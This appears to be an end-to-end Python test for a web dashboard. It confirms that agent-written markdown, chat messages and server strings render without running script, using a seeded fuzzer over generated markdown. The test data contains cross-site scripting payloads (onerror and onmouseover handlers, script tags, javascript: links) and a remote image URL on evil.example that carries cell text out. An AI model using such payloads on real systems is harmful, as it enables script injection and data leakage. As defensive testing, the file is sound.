#!/usr/bin/env python3
"""Agent text never becomes HTML (P0, sweep 12-24): through the REAL page and handler, hostile markdown in a REVIEW attachment, in the standalone file viewer and in a chat message runs no script
and leaves no on* attribute; a seeded fuzz over generated markdown (control characters included) only ever yields the fixed tags and attributes; the other server strings are escaped too."""
import glob
import json
import os
import re

from _e2e import Dash, check, wait_for
from _fakechat import FakeChat
import _e2e

ALT = "![x https://e.example/onerror=window.__rv=1//](nope.png)"
FORGED = "see [a](http://x.example/\x011\x02) and [b](http://y.example/onmouseover=window.__cx=1//)"
REMOTE = "![r](http://evil.example/p.png?d=text-from-a-cell)"
PLAN = f"# Plan\n\n{ALT}\n\n{REMOTE}\n\n- it's `code` and [notes](it's&co.md)\n- {FORGED}\n\n| a | b |\n|---|---|\n| {ALT} | https://ok.example/p?a=1&b=2. |\n"
# every element under `root`: the ones that carry an on* attribute, or a link/source that is not http(s), blob: or a path of this dash
AUDIT = """root=>[...document.querySelectorAll(root+' *')].flatMap(e=>[...e.attributes].filter(a=>(/^on/i.test(a.name)&&!e.matches('.fiimg'))
  ||(['href','src'].includes(a.name)&&!/^(https?:|blob:|\\/(?!\\/))/.test(a.value))).map(a=>e.tagName+' '+a.name+'='+a.value))"""
FLAGS = "[window.__rv,window.__cx,window.__fz].filter(x=>x!==undefined).length"

# What the two renderers may emit: tag -> attribute -> allowed value. Anything else is a hole.
FUZZ = r"""()=>{
  const link=/^https?:\/\/[^\s"<>]+$/,rel=/^(https?:\/\/|\/view\/|\/api\/inbox\/file\?)/,A={href:rel,target:/^_blank$/,rel:/^noopener noreferrer$/},al={style:/^text-align:(center|right|left)$/,class:/^nw$/};
  const OK={A,CODE:{},B:{},I:{},S:{},BR:{},P:{},UL:{},OL:{},LI:{},HR:{class:/^mdhr$/},H1:{},H2:{},H3:{},BLOCKQUOTE:{},THEAD:{},TBODY:{},TR:{},TH:al,TD:al,TABLE:{class:/^mdt$/},PRE:{class:/^mdpre$/},
    SPAN:{class:/^(mdgap|mdb|mimg|mimgp)$/,"data-f":/^[A-Za-z0-9][A-Za-z0-9._-]*$/},DIV:{class:/^(mdpw|mdw|h|mdli|mdbq)$/,style:/^padding-left:\d+px$/},
    BUTTON:{class:/^mdcp$/,type:/^button$/,"aria-label":/^copy this code$/,title:/^copy$/},IMG:{class:/^mdimg$/,src:rel,alt:/^/,loading:/^lazy$/,referrerpolicy:/^no-referrer$/}};
  let s=20261224;const rnd=n=>{s=(Math.imul(s,1103515245)+12345)>>>0;return(s>>>8)%n};
  const ev="onerror=window.__fz=1//",P=["\u0001","\u0002","\u00010\u0002","\u00011\u0002","\u00012\u0002","\u0000","\u001b","\u007f","\t"," ","\n","\n\n","`","```","*","**","_","~~","[","]","(",")","![","](","](http://x.example/","](nope.png)",
    "](javascript:window.__fz=1)","](data:text/html,x)","](//e.example/x)","https://e.example/"+ev,"http://y.example/","https://","<img src=x "+ev+">","<script>window.__fz=1<\/script>","\"","'","&","&quot;","&#39;","&lt;","<",">","\" "+ev,"' "+ev,ev,
    " \"t\")","[screenshot: /u/","[image: a.png]","a.png","x.md","file:","#","# ","> ","- ","1. ","|","|---|---|","| a | b |\n|:-:|--:|\n| ","---","<br>","\\|","a","word",";",".","\u2028"];
  const bad=[],box=document.createElement("div");document.body.appendChild(box);let n=0,els=0;
  const R=[["chat",x=>mdBlocks(x)],["file",x=>mdHtml(x,{id:"a|b\"'",i:0,dir:"d'\"/"})],["file without a folder",x=>mdHtml(x)],["tool row",x=>linkify(esc(x))],["report",x=>lk(x)]];
  for(let k=0;k<6000;k++){let x="";for(let j=2+rnd(12);j>0;j--)x+=P[rnd(P.length)];
    for(const [nm,f] of R){n++;const t=document.createElement("template");t.innerHTML=f(x);if(k%20===0){box.innerHTML="";box.appendChild(t.content.cloneNode(true))}
      for(const e of t.content.querySelectorAll("*")){els++;const al=OK[e.tagName];
        if(!al){bad.push([nm,x,e.tagName]);continue}
        for(const a of e.attributes)if(!al[a.name]||!al[a.name].test(a.value))bad.push([nm,x,e.tagName+" "+a.name+"="+a.value])}
      t.content.querySelectorAll("pre").forEach(e=>e.remove());   // a code block keeps its text as it is, control characters too
      if(nm!=="tool row"&&nm!=="report"&&/[\u0001\u0002]/.test(t.content.textContent))bad.push([nm,x,"a placeholder is left"])}}
  box.remove();return{n,els,bad:bad.slice(0,4),nbad:bad.length}}"""


def seed_review(d):
    """The attachment is a real file under the fixture home; the fixture's review item is pointed at it."""
    h = d.app.HOME
    os.makedirs(f"{h}/Agent/e2e", exist_ok=True)
    with open(f"{h}/Agent/e2e/plan.md", "w") as f:
        f.write(PLAN)
    [st] = glob.glob(f"{h}/.claude/agent-status/review-agent.json")
    with open(st) as f:
        t = f.read()
    with open(st, "w") as f:
        f.write(re.sub(r"/home/user/alpha/plan\.md", f"file:{h}/Agent/e2e/plan.md", t))


def clean(pg, label, root):
    pg.evaluate("root=>document.querySelectorAll(root+' a').forEach(a=>a.dispatchEvent(new MouseEvent('mouseover',{bubbles:true})))", root)
    pg.wait_for_function("[...document.images].filter(i=>i.loading!=='lazy').every(i=>i.complete)", timeout=10000)
    check(f"{label}: no on* attribute, every link and source is http(s) or this dash", pg.evaluate(AUDIT, root) == [], pg.evaluate(AUDIT, root))
    check(f"{label}: no script ran", pg.evaluate(FLAGS) == 0)


d = Dash()
try:
    seed_review(d)
    pg = d.page()
    check("no link's host is looked up before a click", pg.evaluate("document.querySelector('meta[http-equiv=x-dns-prefetch-control]')?.content") == "off")
    calls = []
    pg.context.on("request", lambda r: calls.append(r.url) if "evil.example" in r.url else None)
    pg.evaluate("document.querySelector('.tab[data-t=inbox]').click()")
    check("inbox: the attachment is rendered", wait_for(pg, "!!document.querySelector('#inbox .rvmd td img')", 15000))
    pg.evaluate("document.querySelectorAll('#inbox details').forEach(x=>x.open=true)")
    pg.evaluate("()=>Promise.all([...document.querySelectorAll('#inbox .rvmd img')].map(i=>{i.loading='eager';return i.decode().catch(()=>0)}))")
    clean(pg, "inbox", "#inbox .rvmd")
    remote = "[...document.querySelectorAll('#inbox .rvmd a')].filter(a=>a.href.includes('evil.example')).map(a=>[a.textContent,a.querySelectorAll('img').length])"
    check("inbox: a remote image is a link that names its address", pg.evaluate(remote) == [["r (remote image: http://evil.example/p.png?d=text-from-a-cell)", 0]], pg.evaluate(remote))
    alt = pg.evaluate("document.querySelector('#inbox .rvmd img').alt")
    check("inbox: the alt text is kept as text", alt == "x https://e.example/onerror=window.__rv=1//", alt)
    li = pg.evaluate("(()=>{const a=document.querySelector('#inbox .rvmd li a');return [a.textContent,new URL(a.href).pathname.split('/').pop()]})()")
    check("inbox: a link to a file with ' and & in its name still names that file", li == ["notes", "it's%26co.md"], li)
    au = pg.evaluate("[...document.querySelectorAll('#inbox .rvmd td a')].pop().getAttribute('href')")
    check("inbox: a bare URL is linked without its full stop", au == "https://ok.example/p?a=1&b=2", au)

    url = pg.evaluate("document.querySelector('#inbox a.rvopen').getAttribute('href')")
    vw = pg.context.new_page()  # its own page: viewer mode stops the dash script on purpose, so page errors are not collected here
    vw.goto(d.base + url)
    check("viewer: the file is rendered", wait_for(vw, "!!document.querySelector('#vw td img')", 15000), vw.evaluate("document.body.innerText.slice(0,200)"))
    clean(vw, "viewer", "#vw")
    check("viewer: a remote image is no image either", vw.evaluate("[...document.querySelectorAll('#vw img')].filter(i=>i.src.includes('evil.example')).length") == 0)
    check("showing the file called no remote address", calls == [], calls)

    fc = FakeChat([{"id": "u1", "role": "user", "text": FORGED, "ts": 1}, {"id": "a1", "role": "assistant", "text": FORGED + "\n\n- " + FORGED, "ts": 2},
                   {"id": "t1", "role": "tool", "text": "⚙ Bash " + FORGED, "ts": 3}])
    pg.route("**/api/chat?*", fc.route)
    d.open_chat(pg, "alpha-dev-1")
    check("chat: the message is rendered", wait_for(pg, "document.querySelectorAll('.cw.full .cwlog .m.assistant a').length>=4", 15000))
    clean(pg, "chat", ".cw.full .cwlog")
    hr = pg.evaluate("[...document.querySelectorAll('.cw.full .cwlog .m.user a')].map(a=>a.getAttribute('href'))")
    check("chat: both links keep their own address", hr == ["http://x.example/1", "http://y.example/onmouseover=window.__cx=1//"], hr)
    pg.unroute("**/api/chat?*")  # first: a released poll is asked again at once, and a routed one would be held again for ever
    fc.release()

    ls = pg.evaluate("['\\u2028','\\u2029'].map(c=>{const t=document.createElement('template');t.innerHTML=mdBlocks('- a'+c+'b');return t.content.querySelectorAll('.mdli').length})")
    check("a list item with a Unicode line separator renders (it used to loop for ever)", ls == [1, 1], ls)
    r = pg.evaluate(FUZZ)
    check("fuzz: the renderers ran and produced markup", r["n"] == 30000 and r["els"] > 10000, r)
    check("fuzz: only the fixed tags and attributes, no placeholder left", r["nbad"] == 0, r)
    check("fuzz: no script ran", pg.evaluate(FLAGS) == 0)

    got = pg.evaluate("""()=>[mdInline("**b** *i* ~~s~~ `c` [t `k`](https://a.example/x_y_z) it's https://b.example/q'"),mdInline("[screenshot: /u/it's/p.png]"),linkify(esc("https://c.example/?a&")),mdHtml("![a `c` b](https://d.example/i.png)")]""")
    lnk = lambda u, t: f'<a href="{u}" target="_blank" rel="noopener noreferrer">{t}</a>'  # noqa: E731
    want = ["<b>b</b> <i>i</i> <s>s</s> <code>c</code> " + lnk("https://a.example/x_y_z", "t <code>k</code>") + " it&#39;s " + lnk("https://b.example/q", "https://b.example/q") + "&#39;",
            '<span class="mimg" data-f="p.png"><span class="mimgp">[screenshot: /u/it&#39;s/p.png]</span></span>', lnk("https://c.example/?a", "https://c.example/?a") + "&amp;",
            "<p>" + lnk("https://d.example/i.png", "a <code>c</code> b (remote image: https://d.example/i.png)") + "</p>"]
    for w, g in zip(want, got, strict=True):
        check("ordinary markdown renders as before", w == g, (g, w))

    # B13: strings that come from the server, each with a value that would open an attribute or a tag
    evil = "x\"' onmouseover=window.__cx=1 <img src=x onerror=window.__cx=1>"
    out = pg.evaluate("""v=>{DECL.zz={src:"status-file",badge:v,age_s:1,text:"t"};ORGRUN.zz={runner:"container",net:{mode:v}};CSQ.res=[{name:rows[0].name,text:"abc",ts:v}];DK.sq="abc";FREPOS.zz={t:Date.now(),repos:[{repo:"r",url:"https://x.example",prs:[{number:v,url:"https://x.example",title:"t"}],issues:[]}]};
      const h=[msgHtml({role:v,id:"1",text:"t",ts:1}),agentCell({name:"zz",state:"live"}),runnerChip("zz"),dkContentHtml(),fleetReposHtml("zz"),tsRef({links:[{url:"https://x.example",n:v}]}),rvHtml({id:"q",fileinfo:[{ok:true,kind:v,name:"n",path:"p"}]})];
      delete DECL.zz;delete ORGRUN.zz;delete FREPOS.zz;DK.sq="";CSQ.res=[];
      return h.map(x=>{const t=document.createElement("template");t.innerHTML=x;return[x.length>20,[...t.content.querySelectorAll("*")].filter(e=>[...e.attributes].some(a=>/^on/.test(a.name)&&!e.matches(".fiimg"))||e.matches("img:not(.fiimg)")).length]})}""", evil)
    check("server strings: every builder escapes its value", out == [[True, 0]] * 7, out)
    check("esc covers all five characters", pg.evaluate("esc(`&<>\"'`)") == "&amp;&lt;&gt;&quot;&#39;")
    log = {"events": [{"ts": 1, "kind": "send", "actor": "a", "target": "b", "text": "t", "rc": evil, "src": "s"}], "total": 1, "generated": 1, "kinds": {"send": 1}, "gaps": [], "building": False,
           "sources": [{"name": "n", "path": "p", "mb": evil, "covers": "c", "note": ""}], "delivery_last_24h": {"confirmed": 0, "queued": 0, "unconfirmed": 0}}
    pg.route("**/api/logs", lambda r: r.fulfill(status=200, content_type="application/json", body=json.dumps(log)))
    pg.evaluate("loadLogs()")
    check("logs: the row is drawn", wait_for(pg, "document.querySelectorAll('#ltb tr').length===1", 10000))
    check("logs: rc and size are text", pg.evaluate("document.querySelectorAll('#ltb img,#lsrc img,#ltb [onmouseover]').length") == 0)

    # the configured human name is text wherever the page prints it
    pg2 = pg.context.new_page()
    pg2.on("pageerror", lambda e: d.errs.append(str(e)))
    pg2.route("**/assets/*.js", lambda r: r.fulfill(response=(o := r.fetch()), body=re.sub(r'const HN0="[^"]*"', lambda _: 'const HN0="<b class=hnx>N</b>"', o.text(), count=1)))
    pg2.goto(d.base + "/")
    pg2.wait_for_function("window.__dkReady && rows.length>2", timeout=30000)
    seen = pg2.evaluate("""()=>{const n=[];for(const l of ["table","cards","tree"])for(const v of ["agents","fleets","orgs"]){setLayout(l,true);setView(v);render();n.push(document.body.textContent.includes("<b class=hnx>N</b>")||document.body.textContent.includes("<B CLASS=HNX>N</B>"))}return n}""")
    check("human name: it is on the page as text", any(seen), seen)
    check("human name: it never becomes an element", pg2.evaluate("document.querySelectorAll('.hnx,.HNX').length") == 0)
    check("no page errors", not d.errs, d.errs)
finally:
    d.close()
raise SystemExit(1 if _e2e.bad else 0)
